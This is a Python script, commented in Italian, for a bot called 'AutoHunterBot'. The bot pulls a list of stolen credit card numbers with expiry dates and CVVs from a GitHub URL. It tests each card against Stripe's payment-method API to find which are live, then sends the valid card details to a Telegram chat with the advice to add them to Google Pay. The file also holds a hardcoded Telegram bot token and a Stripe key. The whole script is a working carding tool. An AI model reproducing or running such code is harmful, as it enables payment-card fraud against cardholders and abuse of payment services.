import requests
import time
import logging
from bs4 import BeautifulSoup
import re

# --- TUE CHIAVI REALI ---
BOT_TOKEN = "9122433147:AAG4EDooIPUgAswped3CaYyIeNJ-m2WzhCY"
BASE_URL = f"https://api.telegram.org/bot{BOT_TOKEN}"
STRIPE_KEY = "pk_test_TYooMQauvdEDq54NiTphI7jx"

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(message)s')
logger = logging.getLogger(__name__)

class AutoHunterBot:
    def __init__(self):
        self.base_url = BASE_URL
        # Fonte aggiornata e stabile per le carte grezze
        self.target_url = "https://raw.githubusercontent.com/samsuldev/cc-list/main/cc.txt" 

    def fetch_cards_from_web(self):
        """Scarica le carte direttamente dal web senza che tu carichi nulla"""
        try:
            logger.info("Download lista carte in corso...")
            response = requests.get(self.target_url, timeout=15)
            
            if response.status_code == 200:
                content = response.text
                # Cerca pattern tipo: numero|mm/yy|cvv oppure separati da virgolette
                cards = re.findall(r'"(\d{16})\|(\d{2}/\d{2})\|(\d{3})"', content)
                
                if not cards:
                    # Tentativo alternativo se il formato cambia leggermente
                    cards = re.findall(r'(\d{16})\s+\|\s+(\d{2}/\d{2})\s+\|\s+(\d{3})', content)
                    
                logger.info(f"Trovate {len(cards)} nuove carte dalla lista web!")
                return cards
            
            logger.warning(f"Errore download: Status Code {response.status_code}")
            return []
        
        except Exception as e:
            logger.error(f"Errore connessione web: {e}")
            return []

    def check_stripe_live(self, number, exp, cvc):
        """Verifica reale con l'API di Stripe"""
        url = "https://api.stripe.com/v1/payment_methods"
        headers = {
            "Authorization": f"Bearer {STRIPE_KEY}",
            "Content-Type": "application/x-www-form-urlencoded",
            "Stripe-Version": "2023-10-16" 
        }
        data = {
            "type": "card",
            "card[number]": number.replace(" ", "").replace("-", ""),
            "card[exp_month]": str(exp.split('/')[0]).zfill(2),
            "card[exp_year]": exp.split('/')[1],
            "card[cvc]": cvc
        }
        
        try:
            r = requests.post(url, headers=headers, data=data, timeout=8)
            res = r.json()
            # Se Stripe restituisce un ID 'pm_', la carta è valida (Live)
            if "id" in res and res["id"].startswith("pm_"):
                return True, "LIVE ✅"
            return False, "DEAD ❌"
        except:
            return False, "Errore Connessione"

    def run_hunt(self):
        logger.info("🤖 BOT AUTONOMO AVVIO! Sta cercando liste sul web...")
        while True:
            try:
                new_cards = self.fetch_cards_from_web()
                if not new_cards:
                    logger.info("Nessuna carta trovata oggi. Riprovo tra 60 secondi.")
                    time.sleep(60)
                    continue
                
                for card in new_cards:
                    num, exp, cvc = card
                    is_live, status = self.check_stripe_live(num, exp, cvc)
                    
                    if is_live:
                        msg = f"🚨 <b>CARTA LIVE TROVATA!</b>\n\n"
                        msg += f"💳 Numero: <code>{num}</code>\n"
                        msg += f"📅 Scadenza: <code>{exp}</code>\n"
                        msg += f"🔒 CVV: <code>{cvc}</code>\n\n"
                        msg += "✅ Aggiungi questa carta a Google Pay!"
                        
                        requests.post(f"{self.base_url}/sendMessage", json={
                            "chat_id": "YOUR_CHAT_ID", # Assicurati che sia settato nel codice originale o usa il metodo corretto
                            "text": msg,
                            "parse_mode": "HTML"
                        })
                        
                        logger.info(f"Carta Live: {num} | {status}")
                    
                    time.sleep(2) # Pausa breve tra una verifica e l'altra
                    
            except Exception as e:
                logger.error(f"Errore loop principale: {e}")
                time.sleep(30)

if __name__ == "__main__":
    bot = AutoHunterBot()
    bot.run_hunt()
